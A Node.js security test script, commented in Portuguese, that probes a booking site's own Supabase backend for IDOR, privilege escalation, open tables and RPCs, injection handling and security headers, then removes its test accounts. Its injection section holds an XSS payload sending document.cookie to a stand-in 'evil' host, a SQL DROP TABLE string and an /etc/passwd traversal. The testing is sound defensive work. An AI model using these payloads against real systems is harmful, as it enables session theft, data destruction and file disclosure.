// ════════════════════════════════════════════════════════════════════
// Testes NEGATIVOS de segurança contra o site publicado.
//
// É o que grep não pega: IDOR, escalada de privilégio, injeção tratada
// como texto. Cria contas de teste, tenta abusar, e apaga tudo.
// ════════════════════════════════════════════════════════════════════

import { readFileSync } from 'fs';

// Endereço alvo — sobrescreva com SITE=... para apontar para outro ambiente
const BASE = process.env.SITE ?? 'https://agenda.giovannalash.workers.dev';
const v = Object.fromEntries(
  readFileSync(new URL('../../.dev.vars', import.meta.url), 'utf8').split(/\r?\n/)
    .filter(l => l.includes('=')).map(l => { const i = l.indexOf('='); return [l.slice(0, i), l.slice(i + 1)]; }));
const SB = v.SUPABASE_URL, SVC = v.SUPABASE_SERVICE_KEY, ANON = v.SUPABASE_ANON_KEY;

let pass = 0, fail = 0;
const ok = (c, l, e = '') => { c ? (pass++, console.log(`  ✓ ${l}`)) : (fail++, console.log(`  ✗ ${l}${e ? '  → ' + e : ''}`)); };

const admin = (p, o = {}) => fetch(`${SB}${p}`, { ...o,
  headers: { apikey: SVC, authorization: `Bearer ${SVC}`, 'content-type': 'application/json', ...o.headers } });

const criados = [];

/** Resposta que não é JSON vira erro claro, não "Unexpected token '<'". */
async function json(r, oque) {
  const txt = await r.text();
  try { return JSON.parse(txt); }
  catch { throw new Error(`${oque}: HTTP ${r.status}, resposta não-JSON → ${txt.slice(0, 120)}`); }
}

async function criarConta(nome, telefone = '31900000000') {
  const email = `sec.${Date.now()}.${Math.floor(Math.random() * 1e6)}@exemplo-teste.invalid`;
  const u = await json(await admin('/auth/v1/admin/users', { method: 'POST', body: JSON.stringify({
    email, password: 'SenhaTeste!2026', email_confirm: true,  // audit:ignore — conta descartável de teste
    user_metadata: { nome, telefone } }) }), 'criar conta');

  if (!u.id) throw new Error(`criar conta falhou: ${JSON.stringify(u).slice(0, 140)}`);
  criados.push(u.id);

  const t = await json(await fetch(`${SB}/auth/v1/token?grant_type=password`, { method: 'POST',
    headers: { apikey: ANON, 'content-type': 'application/json' },
    body: JSON.stringify({ email, password: 'SenhaTeste!2026' }) }), 'login');  // audit:ignore — conta descartável de teste

  if (!t.access_token) throw new Error(`login falhou: ${JSON.stringify(t).slice(0, 140)}`);
  return { id: u.id, email, token: t.access_token };
}

const api = (p, token, o = {}) => fetch(`${BASE}${p}`, { ...o,
  headers: { 'content-type': 'application/json', ...(token ? { authorization: `Bearer ${token}` } : {}), ...o.headers } });

const proximaTerca = (offset = 12) => {
  const d = new Date(); d.setUTCHours(12, 0, 0, 0); d.setUTCDate(d.getUTCDate() + offset);
  while (d.getUTCDay() !== 2) d.setUTCDate(d.getUTCDate() + 1);
  return d.toISOString().slice(0, 10);
};

try {
  // ══════════════════════════════════════════════════════════
  console.log('▶ 1. IDOR — cliente A no recurso do cliente B');
  const A = await criarConta('Cliente A');
  const B = await criarConta('Cliente B');
  const DATA = proximaTerca();

  const criado = await (await api('/api/agendamentos', A.token, { method: 'POST',
    body: JSON.stringify({ servico: 'Design de Sobrancelhas', data: DATA, horario: '09:00' }) })).json();
  const idDeA = criado.agendamento?.id;
  ok(!!idDeA, 'A criou o próprio agendamento', JSON.stringify(criado).slice(0, 90));

  const rB = await api(`/api/agendamentos/${idDeA}/cancelar`, B.token, { method: 'POST', body: '{}' });
  ok(rB.status === 404, 'B NÃO cancela o horário de A (404, sem confirmar existência)', String(rB.status));

  const meusDeB = await (await api('/api/agendamentos/meus', B.token)).json();
  ok((meusDeB.futuros ?? []).length === 0, 'B não vê o agendamento de A na própria lista');

  // ══════════════════════════════════════════════════════════
  console.log('\n▶ 2. Escalada de privilégio');
  const ger = await api('/api/gerenciador/dia', A.token);
  ok(ger.status === 404, 'cliente não alcança /api/gerenciador (404, rota não revelada)', String(ger.status));

  const clientes = await api('/api/gerenciador/clientes', A.token);
  ok(clientes.status === 404, 'nem a lista de clientes', String(clientes.status));

  // tenta se promover pela anon key, direto no Supabase
  const promo = await fetch(`${SB}/rest/v1/profiles?id=eq.${A.id}`, { method: 'PATCH',
    headers: { apikey: ANON, authorization: `Bearer ${A.token}`, 'content-type': 'application/json',
               Prefer: 'return=representation' },
    body: JSON.stringify({ papel: 'profissional' }) });
  const corpoPromo = await promo.text();
  const perfil = await (await admin(`/rest/v1/profiles?id=eq.${A.id}&select=papel`)).json();
  ok(perfil[0]?.papel === 'cliente',
     'cliente NÃO consegue se promover a profissional (a policy barra)',
     `papel=${perfil[0]?.papel} http=${promo.status} ${corpoPromo.slice(0, 60)}`);

  // tenta se desbloquear
  await admin(`/rest/v1/profiles?id=eq.${B.id}`, { method: 'PATCH', body: JSON.stringify({ bloqueado: true }) });
  await fetch(`${SB}/rest/v1/profiles?id=eq.${B.id}`, { method: 'PATCH',
    headers: { apikey: ANON, authorization: `Bearer ${B.token}`, 'content-type': 'application/json' },
    body: JSON.stringify({ bloqueado: false }) });
  const pB = await (await admin(`/rest/v1/profiles?id=eq.${B.id}&select=bloqueado`)).json();
  ok(pB[0]?.bloqueado === true, 'cliente bloqueado NÃO se desbloqueia', String(pB[0]?.bloqueado));

  const agBloq = await (await api('/api/agendamentos', B.token, { method: 'POST',
    body: JSON.stringify({ servico: 'Design de Sobrancelhas', data: DATA, horario: '11:00' }) })).json();
  ok(agBloq.codigo === 'CLIENTE_BLOQUEADO', 'e não consegue agendar', agBloq.codigo ?? JSON.stringify(agBloq).slice(0, 60));

  // ══════════════════════════════════════════════════════════
  console.log('\n▶ 3. Leitura direta das tabelas com a chave pública');
  for (const t of ['agendamentos', 'profiles', 'servicos', 'agenda_config', 'bloqueios']) {
    const r = await fetch(`${SB}/rest/v1/${t}?select=*&limit=5`, {
      headers: { apikey: ANON, authorization: `Bearer ${ANON}` } });
    const j = await r.json().catch(() => null);
    const vazou = Array.isArray(j) && j.length > 0;
    ok(!vazou, `${t} não devolve linha para a chave pública`, vazou ? `${j.length} linha(s)!` : '');
  }

  // com JWT de cliente logado (não só anon)
  const comJwt = await fetch(`${SB}/rest/v1/agendamentos?select=nome,telefone&limit=5`, {
    headers: { apikey: ANON, authorization: `Bearer ${A.token}` } });
  const jj = await comJwt.json().catch(() => null);
  ok(!(Array.isArray(jj) && jj.length > 0),
     'nem com JWT de cliente logado', Array.isArray(jj) ? `${jj.length} linha(s)!` : '');

  // ══════════════════════════════════════════════════════════
  console.log('\n▶ 3b. Funções chamadas direto pelo /rpc com a chave pública');
  // Até a migration 011, criar_agendamento era SECURITY DEFINER e
  // executável por qualquer um: com origem 'admin', um anônimo lotava a
  // agenda sem passar pelo Worker. Esta seção só olhava tabelas, e por
  // isso não pegou.
  //
  // As sondas são desenhadas para NÃO gravar nada mesmo que o furo
  // reabra: serviço inexistente, id aleatório. Com a porta fechada a
  // resposta é "permission denied"; aberta, seria o erro de negócio
  // (SERVICO_INVALIDO / NAO_ENCONTRADO) — e o teste falha.
  const sondas = [
    ['criar_agendamento', { p_user_id: null, p_nome: 'sonda', p_telefone: '0', p_servico: '__inexistente__',
                            p_data: DATA, p_horario: '10:00', p_origem: 'admin' }],
    ['remarcar_agendamento', { p_id: '00000000-0000-4000-8000-000000000000', p_data: DATA,
                               p_horario: '10:00', p_servico: '__inexistente__' }],
    ['clientes_sumidos', { p_dias: 0 }],
    ['slots_do_dia', { p_data: DATA }],
  ];
  for (const [fn, corpo] of sondas) {
    for (const [quem, tk] of [['anon', ANON], ['cliente logado', A.token]]) {
      const r = await fetch(`${SB}/rest/v1/rpc/${fn}`, { method: 'POST',
        headers: { apikey: ANON, authorization: `Bearer ${tk}`, 'content-type': 'application/json' },
        body: JSON.stringify(corpo) });
      const t = await r.text();
      const negado = (r.status === 401 || r.status === 403 || r.status === 404)
                     && /permission denied|42501|PGRST202|Could not find/i.test(t);
      ok(negado, `${fn} negado para ${quem}`, `${r.status} ${t.slice(0, 80)}`);
    }
  }

  // ══════════════════════════════════════════════════════════
  console.log('\n▶ 4. Injeção tratada como texto');
  const payloads = [
    { rot: 'SQL',  v: "Bobby'); DROP TABLE agendamentos;--" },
    { rot: 'XSS',  v: '<img src=x onerror="fetch(`//evil/`+document.cookie)">' },
    { rot: 'path', v: '../../etc/passwd' },
  ];
  // O payload NÃO vai no cadastro: o WAF do Supabase devolve página de
  // bloqueio (403 HTML) ao ver <img onerror> no corpo, e o teste morria
  // ali sem chegar ao que interessa. Grava direto na tabela com a
  // service_key — é o mesmo dado que quem atende digitaria — e verifica
  // como ele volta pela API.
  for (const p of payloads) {
    const C = await criarConta(`Payload ${p.rot}`);
    await admin(`/rest/v1/profiles?id=eq.${C.id}`, { method: 'PATCH',
      body: JSON.stringify({ nome: p.v }) });

    const r = await json(await api('/api/agendamentos/eu', C.token), 'ler perfil');
    ok(r.nome === p.v, `${p.rot}: devolvido como texto literal, byte a byte`,
       `esperado ${JSON.stringify(p.v).slice(0, 40)} | recebido ${JSON.stringify(r.nome).slice(0, 40)}`);
  }
  const aindaExiste = await admin('/rest/v1/agendamentos?select=id&limit=1');
  ok(aindaExiste.ok, 'a tabela agendamentos continua existindo depois do payload de DROP');

  // ══════════════════════════════════════════════════════════
  console.log('\n▶ 5. Validação de entrada');
  const casos = [
    ['data inválida',      { servico: 'Design de Sobrancelhas', data: 'nao-e-data', horario: '09:00' }],
    ['horário inválido',   { servico: 'Design de Sobrancelhas', data: DATA, horario: '99:99' }],
    ['serviço inexistente',{ servico: 'Massagem Tailandesa', data: DATA, horario: '09:00' }],
    ['corpo vazio',        {}],
  ];
  for (const [rot, corpo] of casos) {
    const r = await api('/api/agendamentos', A.token, { method: 'POST', body: JSON.stringify(corpo) });
    ok(r.status >= 400 && r.status < 500, `${rot} → ${r.status}`, String(r.status));
  }

  // ══════════════════════════════════════════════════════════
  console.log('\n▶ 6. Resposta de erro não vaza detalhe interno');
  const err = await api('/api/agendamentos/nao-e-uuid/cancelar', A.token, { method: 'POST', body: '{}' });
  const txt = await err.text();
  const vazaInterno = /(stack|at .*\.js:|postgres|pg_|relation |PGRST|supabase\.co|select |from public\.)/i.test(txt);
  ok(!vazaInterno, 'erro genérico, sem stack/SQL/nome de tabela', txt.slice(0, 100));

  const semToken = await api('/api/agendamentos/meus', null);
  ok(semToken.status === 401, 'sem token → 401', String(semToken.status));

  const tokenLixo = await api('/api/agendamentos/meus', 'eyJhbGciOiJIUzI1NiJ9.lixo.lixo');
  ok(tokenLixo.status === 401, 'token forjado → 401', String(tokenLixo.status));

  // ══════════════════════════════════════════════════════════
  console.log('\n▶ 7. Cabeçalhos de segurança');
  const h = (await fetch(`${BASE}/entrar`)).headers;
  const csp = h.get('content-security-policy') ?? '';
  ok(/script-src 'self'/.test(csp) && !/unsafe-inline[^;]*script/.test(csp),
     "CSP com script-src 'self' e sem unsafe-inline em script", csp.slice(0, 60));
  ok(h.get('x-frame-options') === 'DENY', 'X-Frame-Options: DENY', h.get('x-frame-options'));
  ok(h.get('x-content-type-options') === 'nosniff', 'nosniff presente');
  ok(/frame-ancestors 'none'/.test(csp), "frame-ancestors 'none'");
  ok(!h.get('x-powered-by'), 'sem X-Powered-By revelando a stack');
  ok(/max-age=\d{7,}/.test(h.get('strict-transport-security') ?? ''), 'HTTPS forçado (HSTS)', h.get('strict-transport-security'));

} catch (e) {
  fail++; console.log('\n✗ ERRO NO TESTE:', e.message);
} finally {
  console.log('\n▶ Limpando');
  for (const id of criados) {
    await admin(`/rest/v1/agendamentos?user_id=eq.${id}`, { method: 'DELETE' });
    await admin(`/auth/v1/admin/users/${id}`, { method: 'DELETE' });
  }
  const restam = await (await admin('/rest/v1/profiles?select=nome')).json();
  ok(!restam.some(p => /Cliente A|Cliente B|Bobby|img src|etc\/passwd/.test(p.nome)),
     'nenhuma conta de teste ficou no banco', restam.map(p => p.nome).join(', '));
}

console.log(`\n${'═'.repeat(54)}`);
console.log(fail === 0 ? `✅ ${pass} verificações passaram` : `❌ ${pass} passaram, ${fail} FALHARAM`);
process.exit(fail === 0 ? 0 : 1);
